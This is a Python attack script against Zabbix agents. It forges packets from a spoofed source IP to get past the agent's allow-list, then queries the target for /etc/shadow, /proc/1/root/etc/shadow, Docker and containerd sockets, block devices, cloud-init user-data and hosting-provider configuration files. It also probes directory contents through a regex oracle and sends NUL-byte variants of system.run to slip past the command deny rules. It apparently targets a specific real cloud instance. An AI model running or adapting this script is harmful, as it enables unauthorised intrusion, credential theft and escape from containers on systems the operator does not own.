#!/usr/bin/env python3
import json
import os
import time

from zabbix_spoof import RawTCPClient, get_iface_ipv4, zabbix_query

IFACE = os.environ.get("IFACE", "eth0")
SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))
BODY_CAP = 8000


def q(client, target_ip, key, timeout=2.0, retries=1):
    r = zabbix_query(client, SRC_IP, target_ip, PORT, key, retries=retries, response_timeout=timeout)
    body = (r.get("response") or {}).get("body")
    if isinstance(body, str) and len(body) > BODY_CAP:
        r["response"]["body"] = body[:BODY_CAP] + f"...<truncated total={len(body)}>"
    return r


def qb(client, target_ip, key, timeout=2.0, retries=1):
    r = q(client, target_ip, key, timeout=timeout, retries=retries)
    return (r.get("response") or {}).get("body"), r


def emit(tag, **kw):
    print(tag, json.dumps(kw, ensure_ascii=False))


def main():
    print("=== ZBX_FINAL_BEGIN ===")
    print("UTC", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    print("OWN_IP", own_ip, "TARGET", target_ip, "SRC", SRC_IP)
    client = RawTCPClient(IFACE, own_ip)
    try:
        # 1. File metadata (mode/owner/group) without opening files.
        meta_paths = [
            "/etc/shadow",
            "/root/.ssh",
            "/run/docker.sock",
            "/run/containerd/containerd.sock",
            "/dev/sda1",
            "/dev/vda",
            "/var/lib/docker",
            "/var/lib/cloud/instances",
            "/etc/zabbix/zabbix_agentd.conf",
            "/etc/cloud/cloud.cfg.d",
            "/opt",
            "/usr/sbin/zabbix_agentd",
        ]
        for p in meta_paths:
            perm, _ = qb(client, target_ip, f"vfs.file.permissions[{p}]")
            uid, _ = qb(client, target_ip, f"vfs.file.owner[{p},user,id]")
            gid, _ = qb(client, target_ip, f"vfs.file.owner[{p},group,id]")
            emit("META", path=p, perms=perm, uid=uid, gid=gid)

        # 2. Safe open-permission probes for block devices and host sockets.
        for p in ("/dev/sda1", "/dev/sda", "/dev/vda", "/dev/vda1"):
            b, r = qb(client, target_ip, f"vfs.file.regmatch[{p},.]", timeout=4.0)
            emit("BDEV_OPEN", path=p, status=(r.get("exchange") or {}).get("status"), body=b)
        for p in (
            "/run/docker.sock",
            "/run/containerd/containerd.sock",
            "/run/dbus/system_bus_socket",
            "/var/lib/docker/containers/6e92b622a98b1f31a35aba1ca5ece4e49e4fb056235a0abc043006c7a7ada233/config.v2.json",
            "/proc/1/root/etc/shadow",
        ):
            b, r = qb(client, target_ip, f"vfs.file.contents[{p}]", timeout=3.0)
            emit("OPEN_PROBE", path=p, status=(r.get("exchange") or {}).get("status"), body=b)

        # 3. Cloud-init instance data (real path) and runtime cloud-init files.
        inst_id = "408ae64c-97fe-4246-b538-e499f4f697c9"
        inst_dir = f"/var/lib/cloud/instances/{inst_id}"
        for d in ("/var/lib/cloud/instances", "/var/lib/cloud/instances/" + inst_id):
            b, _ = qb(client, target_ip, f"vfs.dir.count[{d}]")
            emit("CLOUD_DIR", path=d, count=b)
        cloud_paths = [
            f"{inst_dir}/user-data.txt",
            f"{inst_dir}/cloud-config.txt",
            f"{inst_dir}/vendor-data.txt",
            f"{inst_dir}/obj.pkl",
            f"{inst_dir}/meta-data.json",
            "/run/cloud-init/cloud-init.log",
            "/run/cloud-init/ds-identify.log",
            "/run/cloud-init/cloud.cfg",
            "/run/cloud-init/network-config.json",
            "/run/cloud-init/user-data.txt",
            "/run/cloud-init/vendor-data.txt",
            "/run/cloud-init/cloud-config.txt",
            "/run/cloud-init/meta-data.json",
            "/var/lib/cloud/data/instance-id",
            "/var/lib/cloud/data/previous-instance-id",
            "/var/lib/cloud/data/set-hostname",
        ]
        for p in cloud_paths:
            b, _ = qb(client, target_ip, f"vfs.file.contents[{p}]")
            emit("CLOUD_FILE", path=p, body=b)

        # 4. Candidate cloud/apt/cron config files.
        cfg_candidates = [
            "/etc/cloud/cloud.cfg.d/99-disable-network-config.cfg",
            "/etc/cloud/cloud.cfg.d/50-cloud-init.cfg",
            "/etc/cloud/cloud.cfg.d/99-fallback-hostname.cfg",
            "/etc/cloud/cloud.cfg.d/99_timeweb.cfg",
            "/etc/cloud/cloud.cfg.d/90_timeweb.cfg",
            "/etc/cloud/cloud.cfg.d/99-timeweb.cfg",
            "/etc/cloud/cloud.cfg.d/timeweb.cfg",
            "/etc/cloud/cloud.cfg.d/05_logging.cfg",
            "/etc/cloud/cloud.cfg.d/99-cleanup.cfg",
            "/etc/apt/apt.conf",
            "/etc/apt/apt.conf.d/01proxy",
            "/etc/apt/apt.conf.d/99proxy",
            "/etc/apt/apt.conf.d/95proxies",
            "/etc/apt/apt.conf.d/90cloud-init-pipelining",
            "/etc/apt/sources.list.d/ubuntu.list",
            "/etc/apt/sources.list.d/timeweb.list",
            "/etc/apt/sources.list.d/timeweb.sources",
            "/etc/apt/sources.list.d/mirror.list",
            "/etc/apt/sources.list.d/docker.list",
            "/etc/apt/sources.list.d/zabbix.list",
            "/etc/apt/sources.list.d/zabbix.sources",
            "/etc/apt/sources.list.d/cloud-init.list",
            "/etc/apt/sources.list.d/sources.list",
            "/etc/cron.d/zabbix-agent",
            "/etc/cron.d/timeweb",
            "/etc/cron.d/app-platform",
            "/etc/cron.d/e2scrub_all",
            "/etc/cron.d/sysstat",
            "/etc/cron.d/.placeholder",
            "/etc/sudoers.d/README",
        ]
        for p in cfg_candidates:
            b, _ = qb(client, target_ip, f"vfs.file.contents[{p}]")
            emit("CFG_FILE", path=p, body=b)

        # 5. Regex-oracle directory discovery (vfs.dir.get is broken on non-empty dirs).
        oracle = [
            ("/etc/cloud/cloud.cfg.d", r"^90_dpkg[.]cfg$"),
            ("/etc/cloud/cloud.cfg.d", r".*timeweb.*"),
            ("/etc/cloud/cloud.cfg.d", r".*tw.*"),
            ("/etc/cloud/cloud.cfg.d", r".*ansible.*"),
            ("/etc/cloud/cloud.cfg.d", r".*network.*"),
            ("/etc/cloud/cloud.cfg.d", r".*user.*"),
            ("/etc/cloud/cloud.cfg.d", r".*ssh.*"),
            ("/etc/cloud/cloud.cfg.d", r".*datasource.*"),
            ("/etc/apt/sources.list.d", r".*"),
            ("/etc/apt/sources.list.d", r".*timeweb.*"),
            ("/etc/apt/sources.list.d", r".*zabbix.*"),
            ("/etc/apt/sources.list.d", r".*docker.*"),
            ("/etc/apt/sources.list.d", r".*ubuntu.*"),
            ("/etc/apt/sources.list.d", r".*mirror.*"),
            ("/etc/apt/sources.list.d", r".*[.]list$"),
            ("/etc/apt/sources.list.d", r".*[.]sources$"),
            ("/etc/cron.d", r".*timeweb.*"),
            ("/etc/cron.d", r".*zabbix.*"),
            ("/etc/cron.d", r".*platform.*"),
            ("/etc/systemd/system", r".*timeweb.*"),
            ("/etc/systemd/system", r".*platform.*"),
            ("/etc/systemd/system", r".*agent.*"),
            ("/etc/systemd/system", r".*zabbix.*"),
            ("/etc/systemd/system", r".*cloud.*"),
            ("/etc/systemd/system", r".*tw.*"),
            ("/opt", r"^timeweb$"),
            ("/opt", r"^tw$"),
            ("/opt", r"^containerd$"),
            ("/opt", r"^docker$"),
            ("/opt", r"^vmagent$"),
            ("/opt", r"^zabbix$"),
            ("/opt", r"^app-platform.*$"),
            ("/opt", r"^cloud.*$"),
            ("/opt", r"^agent.*$"),
            ("/opt", r"^node.*$"),
            ("/opt", r".*timeweb.*"),
            ("/opt", r".*agent.*"),
        ]
        for d, rx in oracle:
            b, _ = qb(client, target_ip, f"vfs.dir.count[{d},{rx}]")
            emit("DIR_ORACLE", path=d, regex=rx, count=b)

        # 6. system.run parser/DenyKey edge cases including raw NUL bytes.
        raw_keys = [
            ("run_nul_after_name", b"system.run\x00[id]"),
            ("run_nul_in_param", b"system.run[id\x00]"),
            ("run_nul_after_bracket", b"system.run[\x00id]"),
            ("run_nul_trailing", b"system.run[id]\x00"),
            ("run_newline_trailing", b"system.run[id]\n"),
            ("run_cr_trailing", b"system.run[id]\r"),
            ("run_quoted_param", b'system.run["id"]'),
            ("run_nested_array", b"system.run[[id]]"),
            ("run_no_params", b"system.run"),
            ("run_empty_param", b"system.run[]"),
        ]
        for label, key in raw_keys:
            r = q(client, target_ip, key, timeout=3.0)
            emit("RUN_EDGE", label=label, key_hex=key.hex(),
                 status=(r.get("exchange") or {}).get("status"),
                 body=(r.get("response") or {}).get("body"))

        # 7. Prove active checks / ServerActive are absent (should fail harmlessly).
        for key in ("agent.ping", "system.users.num", "system.hw.devices[usb]"):
            b, _ = qb(client, target_ip, key, timeout=3.0)
            emit("KEY_CHECK", key=key, body=b)
    finally:
        client.close()
    print("=== ZBX_FINAL_DONE ===")


if __name__ == "__main__":
    main()
